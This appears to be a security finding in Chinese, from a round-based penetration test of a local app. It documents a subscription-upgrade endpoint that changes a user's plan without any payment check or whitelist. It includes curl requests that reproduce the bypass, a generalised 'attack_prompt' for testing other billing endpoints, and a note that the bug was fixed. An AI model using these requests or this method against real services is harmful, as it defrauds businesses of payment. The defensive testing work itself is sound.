# VULN-043 订阅升级无支付校验 + 套餐值无白名单 → 免费自助升级 pro，绕过付费墙

- type: Business-Logic / Broken-Payment-Flow / Paywall-Bypass
- discovered_round: 26
- severity: high
- endpoint: POST /api/subscription/upgrade
- repro:
  ```bash
  curl -s -o /dev/null -w "%{http_code}\n" http://localhost:3000/api/analytics -H "Authorization: Bearer $FREE"   # 402 pro plan required
  curl -s -X POST http://localhost:3000/api/subscription/upgrade -H 'Content-Type: application/json' -H "Authorization: Bearer $FREE" -d '{"plan":"pro"}'   # {"plan":"pro"} 无支付
  curl -s -o /dev/null -w "%{http_code}\n" http://localhost:3000/api/analytics -H "Authorization: Bearer $FREE"   # 200 解锁
  curl -s -X POST http://localhost:3000/api/subscription/upgrade -H 'Content-Type: application/json' -H "Authorization: Bearer $FREE" -d '{"plan":"enterprise"}'   # 接受任意值
  ```
- evidence: free → 402；upgrade {plan:pro} 无支付即 200 且解锁 analytics（第二账号复现一致）；{plan:enterprise} 被接受（无白名单）。paywall 校验本身有效（analytics 查 plan==='pro'），但升级不验支付。
- root_cause_guess: upgrade 直接 `user.plan = req.body.plan`，无支付事件绑定、无套餐白名单。
- attack_prompt: 「升级/购买/兑换/改套餐/加额度」端点核心问：服务端是否验证了"钱真的收到了"——状态变更是否绑定可信支付事件（网关回调/已验证收据/带签名 webhook），还是仅凭客户端请求就改 plan/credits/entitlement。测法：未付费账号直接调升级设最高档，再访问付费功能确认解锁；提交任意/越级 plan 测白名单；credits/seats/expiry 测 mass-assign。判据：无支付事件即可变更计费状态、或客户端可控套餐等级即命中。
- status: fixed-in-round-27 (regression-verified by attacker: self-upgrade -> 402, plan stays free; plan set only via admin-gated POST /api/admin/users/:id/plan which returns 403 for normal users)
